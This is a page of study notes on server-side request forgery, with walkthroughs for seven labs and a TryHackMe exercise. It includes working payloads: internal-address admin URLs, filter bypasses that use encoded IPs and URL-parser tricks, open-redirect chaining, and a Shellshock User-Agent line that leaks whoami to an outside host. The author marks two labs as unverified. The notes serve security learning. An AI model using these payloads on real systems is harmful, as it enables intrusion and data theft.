[Home](../README.md) / [All topics](README.md) / Files and server

# Server-side request forgery (SSRF)

| At a glance | |
|---|---|
| **What it means** | An attacker makes the server visit addresses on their behalf. |
| **What can go wrong** | Internal admin pages, services and cloud credentials are reached. |
| **Best fix** | Validate the input and allow only known destinations. |
| **Practice** | 7 labs, step by step |

**Go to:** [What it is](#what-it-is) · [Impact](#impact) · [Example: an SMS feature](#example-an-sms-feature) · [Useful tool](#useful-tool) · [Labs](#labs) · [Labs: blind SSRF](#labs-blind-ssrf) · [TryHackMe lab](#tryhackme-lab) · [Mitigation](#mitigation)

## What it is

The attacker controls an address that the server connects to. The server may then reach internal systems that are not open to the internet, or send sensitive data to an outside system. It works because internal systems often trust each other.

## Impact

- Internal admin pages and services are reached.
- Cloud credentials are read from the metadata address.
- Secret keys are sent to the attacker.
- Internal networks are mapped.
- Sometimes it leads to running commands.

## Example: an SMS feature

1. The browser sends `GET /sms?server=srv3.sms.thm&msg=hello`.
2. The web server builds a new address from that input: `https://srv3.sms.thm/api/send?msg=hello`.
3. The web server calls the SMS provider and adds its secret `X-API-Key`.

If an attacker changes `server` to their own address, the web server sends them the secret key.

## Useful tool

[webhook.site](https://webhook.site) shows incoming requests. Do not send client data to it.

## Labs

Select a lab to open its steps.

In labs 1 to 5, open a product, click **Check stock** and send the request to Repeater. The goal is to delete `carlos`.

<details>
<summary><b>Lab 1: Basic SSRF against the server itself</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** The server trusts requests that come from itself.

**Steps**

1. Change `stockApi` to `http://localhost/admin`. The admin page appears.
2. Read the delete link in the HTML.
3. Send:

```text
stockApi=http://localhost/admin/delete?username=carlos
```

</details>

<details>
<summary><b>Lab 2: SSRF against another internal system</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** The admin panel is somewhere in the internal network. Let Intruder look for it.

**Steps**

1. Send the request to Intruder with `stockApi=http://192.168.0.1:8080/admin`.
2. Mark the last number of the address and test 1 to 254.
3. One address returns 200.
4. Send `/admin/delete?username=carlos` to that address.

</details>

<details>
<summary><b>Lab 3: Blacklist filter</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** The words `localhost`, `127.0.0.1` and `admin` are blocked. Write them differently.

**Steps**

1. Use the short form `http://127.1/`. It works.
2. Encode the `a` of `admin` twice:

```text
http://127.1/%2561dmin
```

3. Send:

```text
stockApi=http://127.1/%2561dmin/delete?username=carlos
```

**Other tricks**

- `127.0.0.1` can also be written `2130706433` or `017700000001`.
- Use your own domain name that points to `127.0.0.1`.
- Use different letter case.
- Use your own URL that redirects to the target. Try different redirect codes, or a change from `http:` to `https:`.

</details>

<details>
<summary><b>Lab 4: Whitelist filter</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** Only `stock.weliketoshop.net` is allowed. The checker and the fetcher read this address differently, because of `@` and a twice-encoded `#`.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. `http://username@stock.weliketoshop.net/` is accepted, so a name before `@` is allowed.
2. Adding `#` after the name is refused. Encode it twice as `%2523`. The odd error suggests that the server tried to connect to "username".
3. Replace the name with `localhost:80` and send:

```text
stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
```

</details>

<details>
<summary><b>Lab 5: Through an open redirect</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** The filter allows only the shop's own site, but that site has a page that redirects anywhere.

**Steps**

1. Click **Next product**. The `path` value is used for a redirect.
2. Send:

```text
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

</details>

## Labs: blind SSRF

The server sends the request but doesn't show you the reply.

<details>
<summary><b>Lab 6: Out-of-band detection</b></summary>

**Goal:** Make the server contact you.

**Method:** Analytics software visits the address in the `Referer` header.

**Steps**

1. Send a product page request to Repeater.
2. Put your Collaborator address in the `Referer` header and send it.
3. Poll **Collaborator**. DNS and HTTP requests confirm it.

</details>

<details>
<summary><b>Lab 7: Shellshock</b></summary>

**Goal:** Learn the name of the user on an internal server.

**Method:** Shellshock is an old Bash bug: text that looks like a function makes Bash run what follows it. The analytics software passes your `User-Agent` to the internal server.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Send a product page request to Intruder.
2. Set the `User-Agent` to:

```text
() { :; }; /usr/bin/nslookup $(whoami).YOUR-COLLABORATOR
```

3. Set the `Referer` to `http://192.168.0.1:8080`, mark the last number and test 1 to 255.
4. Poll **Collaborator**. The user name is the first part of the domain name. Submit it.

</details>

## TryHackMe lab

1. Create `server.py`, which saves incoming data to `data.html`.
2. Run it:

```bash
sudo chmod +x server.py && sudo python3 server.py
```

3. Make the target send a request to it.
4. Read `data.html` for information about the server.

Example addresses from the lab:

```text
http://hrms.thm/?url=localhost/url
http://hrms.thm/url.php?id=192.168.2.10/bigImage.jpg
```

## Mitigation

1. Validate the input and allow only known destinations.
2. Block unnecessary outgoing connections with a firewall.
3. Monitor for unusual requests.
4. Test regularly.

---

Previous: [Directory listing](31-directory-listing.md) | Next: [Insecure deserialization](33-insecure-deserialization.md)
